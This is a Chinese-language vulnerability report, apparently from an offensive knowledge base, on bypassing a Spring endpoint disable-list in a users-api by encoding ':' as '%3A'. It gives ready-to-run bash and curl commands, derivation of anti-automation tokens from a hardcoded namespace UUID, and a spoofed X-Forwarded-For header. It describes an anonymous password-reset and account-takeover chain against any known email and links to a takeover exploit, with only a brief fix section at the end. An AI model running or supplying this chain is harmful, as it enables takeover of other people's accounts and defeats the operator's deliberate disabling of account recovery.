# users-api：上游 Spring「端点禁用名单」（405 NOT_ALLOWED）可被 %3A 编码绕过

## 摘要 / 原理
链路是 `Cloudflare → Envoy → Spring Boot`。在 Envoy 之后、Spring 之内还有一层**应用级「端点禁用名单」**：
运营把某些 action 关掉后，名单按**原始 URI 字符串**匹配含冒号的 action
（如 `/na/v1/users/password-recovery/email:init`），命中即返回：

```
HTTP/2 405
content-length: 38
x-envoy-upstream-service-time: 4
{"status":405,"error":"NOT_ALLOWED"}
```

把路径里的 `:` 换成 `%3A`，字面匹配失配，请求被正常送进 Spring MVC 的 action 解析，
被关闭的 action 全部重新可达（匿名）。最严重一条：`password-recovery/email%3Ainit` 匿名 **204 + Set-Cookie**，
真实发出找回邮件；配合已实测的 `email%3Aconfirm` 改密闭环 = **匿名重新打开运营关闭的账号找回能力**。

## 与相邻层的区别（判据不要混）
| 层 | 拦截形态 | 绕过手法 | 库内条目 |
|---|---|---|---|
| 前置 Envoy `/na/v1/internal` ACL | `403 + text/html(134B) + 无 x-envoy-upstream-service-time` | 单字符编码 `i→%69` | id 1542 |
| 上游 Spring 端点禁用名单 | `405 + JSON {"error":"NOT_ALLOWED"}(38B) + 有 x-envoy-upstream-service-time` | `:→%3A` | 本条 |
| 品牌级访问控制（如 GA 租户） | `403 {"error":"ACCESS_DENIED","status":"403"}` | 编码无效 | 本条阴性对照 |

同一次侦察里 `internal/*` 字面与编码**均 403**（网关 ACL），不要拿 internal 前缀验证本手法。

## 前置条件
- 目标可达 `https://users-api.<operator-domain>`（无需账号 / Cookie / Authorization）。
- 反自动化三件套**可客户端自推导**（不是凭据）：
  - `X-CLIENT-TOKEN` = 任意 uuid4
  - `X-XSRF-TOKEN-users` = `uuid5(UUID('1b671a64-40d5-491e-99b0-da01ff1f3341'), X-CLIENT-TOKEN)`
  - `X-SAH-DEVICE` = 任意 uuid4
- `Origin: https://<operator-domain>`（该网关有 Origin 白名单，非本域 Origin 会 403/20B）。
- `X-Forwarded-For` 用目标市场国家的 IP（NA 例：102.68.1.1）。
- 一个自控邮箱（观察业务分叉；临时邮箱足够）。
- 执行机有系统代理时 `curl --noproxy '*'`。可用 `?country=NA&locale=en&group=g4&platform=desktop`。

## 复现（bash）
```bash
H=users-api.<operator-domain>
CT=$(python3 -c 'import uuid;print(uuid.uuid4())')
XS=$(python3 -c "import uuid;print(uuid.uuid5(uuid.UUID('1b671a64-40d5-491e-99b0-da01ff1f3341'),'$CT'))")
DEV=$(python3 -c 'import uuid;print(uuid.uuid4())')
BODY='{"email":"<self-controlled@example.com>"}'
HDR=(-H "X-CLIENT-TOKEN: $CT" -H "X-XSRF-TOKEN-users: $XS" -H "X-SAH-DEVICE: $DEV"
     -H "Origin: https://<operator-domain>" -H "X-Forwarded-For: 102.68.1.1"
     -H "Content-Type: application/json" -H "User-Agent: Mozilla/5.0")

# ① 对照：字面冒号 → 期望 405 {"error":"NOT_ALLOWED"} 38B，无 Set-Cookie
curl -sk -D- --http2 --noproxy '*' -X POST \
  "https://$H/na/v1/users/password-recovery/email:init?country=NA&locale=en&group=g4&platform=desktop" \
  "${HDR[@]}" --data "$BODY"

# ② 绕过：%3A → 期望 204 + Set-Cookie: __Secure_sah_id=...; Path=/na; Domain=.<operator-domain>
curl -sk -D- --http2 --noproxy '*' -X POST \
  "https://$H/na/v1/users/password-recovery/email%3Ainit?country=NA&locale=en&group=g4&platform=desktop" \
  "${HDR[@]}" --data "$BODY"
```

## 同一手法对其它被关 action 的档位（NA v1，均为编码后）
| 路径（`%3A` 形式） | 编码后响应 | 含义 |
|---|---|---|
| `registration/full%3Ainit` | 400 `{"violations":[{"field":"phoneNumberDto"…},{"field":"password"…},{"field":"confirmPassword"…}]}` | 已进参数校验层 |
| `registration/full%3Averify-pin` | 400 `{"violations":[{"field":"pin","details":"must not be blank"}]}` | 已进业务层 |
| `registration/full%3Aresend-pin` | 500 `Cannot invoke "co.editec.users.dto.PhoneNumberDto.getPrefix()"…` | 已进业务层（NPE） |
| `registration/quick%3Ainit` | 400（216B，同 phoneNumberDto/password） | 已进校验层 |
| `password-recovery/email%3Aconfirm` | 400 `{"violations":[{"field":"token"…},{"field":"confirmPassword"…}]}` | 改密入口重开 |
| `/tg/v3/users/registration/quick%3Ainit` | 401 `{"status":401,"error":"IP_LIMIT_FAILED"}` | 业务限速码（非 405），该租户受 IP 限速 |

## 阴性对照（证明 405 是显式名单，不是"含冒号/未知路径一律拒"）
- `registration/zzq:init`（未知 action）字面 → **401 Unauthorized**，不是 405。
- `/na/v1/zzq:nothing` 字面 → 401。
- `%253A`（双编码）→ 400 + 1556B Tomcat HTML 错误页（未进业务）。
- `':'→';'` → 400 Spring 默认错误（`"path":"/v1/users/...;init"`）。
- `':'→'/'` 或尾点 → 401（路由不匹配）。
- `/na/v1/internal/users/me:is-logged-in` 字面与编码 **均 403 134B**（网关 ACL，另一层）。
- `GA` 品牌 `/ga/v3/users/registration/full:init` 与 `password-recovery/email:init` 字面 **403 ACCESS_DENIED**，`%3A` 后同字节 403（品牌级控制不可绕）。
- `/ao/v1/.../full:init` 字面/编码均 404；`/na/v2`、`/tg/v2` 的 `full:init` → 401（无 v2 路由）。

## 判据
| 观察 | 判定 |
|---|---|
| 字面 405 + `{"error":"NOT_ALLOWED"}` + `x-envoy-upstream-service-time` 存在 | 命中上游应用名单（不是边缘统一块） |
| `%3A` 后 204/400/500 业务语义 + 有上游耗时头 | 绕过成立 |
| `%3A` 后返回 403 `ACCESS_DENIED`（同字节） | 品牌级/租户级控制，不可绕，换品牌 |
| `%3A` 后仍 404/405 + 无上游耗时头 | 名单已升级为解码后匹配，本手法失效 |
| 405 但无 `x-envoy-upstream-service-time`/`via` | 来自边缘统一块，不能归因为应用名单 |

## 失败常见原因
1. **走系统代理**：会落到别的边缘/被改写，`--noproxy '*'` 复测。
2. **缺三件套 / XSRF 推导错**：返回 400/401 与名单无关；确认 `uuid5` 命名空间 UUID 与 clientToken 大小写一致。
3. **Origin 非本域**：网关 Origin 白名单直接 403（约 20B），不是名单问题。
4. **拿 internal 前缀试**：那层是 Envoy ACL（403 HTML），跟本手法无关（见 id 1542）。
5. **只发一次**：名单与业务层都在上游，需"字面/编码"成对请求才能归因；单发编码后的 204 无法证明绕过了什么。

## 影响闭环
`email%3Ainit` 匿名 204 收信（UUID token）→ `password-recovery/email%3Aconfirm` 交 token + 新口令改密 → 新密登录 200、旧密 401。
即运营在 NA 租户关闭的账号找回链路被匿名重新打开；对任一已知注册邮箱可尝试接管
（库内 id 1615 为 TG 租户同链路的账号接管 exp，可配合使用）。

## 证伪条件
任一条被 405 的 action 在 `%3A` 后仍返 405/404，或 405 响应完全不带 `x-envoy-upstream-service-time`/`via`
（即来自边缘统一块）→ 本判断不成立。本批 6/6 全部进入业务层。

## 修复建议
- 名单改为在 Spring `HandlerMapping` 层按**解码后的规范化路径**匹配（`UriComponents`/`getRequestURI` 解码后比对），
  不要用原始 `getRequestURI()` 字符串 contains/literal 匹配；
- 或者在网关层按解码后的 path 做 allowlist（正向放行），而非应用层黑名单；
- `password-recovery/email:init`、`email:confirm` 这类高价值 action 关闭时应同时禁用对应路由映射，而不是仅靠名单。